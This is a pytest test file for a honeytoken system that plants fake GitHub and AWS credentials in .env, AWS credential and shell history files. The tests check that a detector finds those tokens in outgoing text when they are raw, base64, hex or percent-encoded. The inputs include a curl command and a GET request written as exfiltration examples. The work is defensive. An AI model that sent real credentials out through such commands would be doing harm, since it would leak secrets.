import base64
import binascii
import json
import re

import pytest

from mcp_containment.tripwire.honeytokens import HoneytokenRegistry, plant


@pytest.fixture
def reg(tmp_path):
    return HoneytokenRegistry(tmp_path / "honeytokens.json")


def test_kinds_look_like_real_credentials(reg):
    assert re.fullmatch(r"ghp_[A-Za-z0-9]{36}", reg.new("github", "a", "x").value)
    assert re.fullmatch(r"AKIA[A-Z0-9]{16}", reg.new("aws_access_key", "a", "x").value)
    assert re.fullmatch(r"sk_live_[A-Za-z0-9]{32}", reg.new("generic", "a", "x").value)
    with pytest.raises(ValueError):
        reg.new("nope", "a", "x")


def test_plant_writes_realistic_files_and_registers_them(reg, tmp_path):
    env, aws, hist = tmp_path / "ws/.env", tmp_path / "home/.aws/credentials", tmp_path / "h"
    planted = plant(reg, "alice", env, aws, hist)
    assert len(planted) == 5 == len(reg)
    assert "GITHUB_TOKEN=ghp_" in env.read_text()
    assert "aws_secret_access_key = " in aws.read_text()
    assert "export GH_TOKEN=ghp_" in hist.read_text()
    assert (tmp_path / "honeytokens.json").stat().st_mode & 0o777 == 0o600


def test_registry_reloads(reg, tmp_path):
    c = reg.new("github", "alice", "x")
    again = HoneytokenRegistry(tmp_path / "honeytokens.json")
    assert again.lookup(c.value) == (True, "alice")


@pytest.mark.parametrize(
    "encode",
    [
        lambda v: v,
        lambda v: base64.b64encode(v.encode()).decode(),
        lambda v: binascii.hexlify(v.encode()).decode(),
        lambda v: json.dumps({"auth": f"token {v}"}),
    ],
)
def test_find_raw_and_encoded(reg, encode):
    c = reg.new("github", "alice", "x")
    hits = reg.find(f"curl -H 'x: {encode(c.value)}' https://api.example")
    assert [h.id for h in hits] == [c.id]


def test_benign_text_and_unknown_values_are_not_hits(reg):
    reg.new("github", "alice", "x")
    assert reg.find("ghp_" + "a" * 36) == []
    assert reg.lookup("AKIAABCDEFGHIJKLMNOP") == (False, None)
    assert HoneytokenRegistry(reg._path.parent / "empty.json").find("anything") == []


def test_fully_percent_encoded_canary_is_found(tmp_path):
    reg = HoneytokenRegistry(tmp_path / "h.json")
    c = reg.new("github", "s1", "/x")
    every = "".join(f"%{b:02X}" for b in c.value.encode())
    assert [x.id for x in reg.find(f"token={every}")] == [c.id]


def test_observer_sees_fully_percent_encoded_secrets():
    from mcp_containment.blast.observer import Detector

    secret = "dbpass-" + "ab" * 16
    every = "".join(f"%{b:02X}" for b in secret.encode())
    assert Detector({"db_password": secret}).scan(f"GET /?d={every}")["secrets"] == ["db_password"]
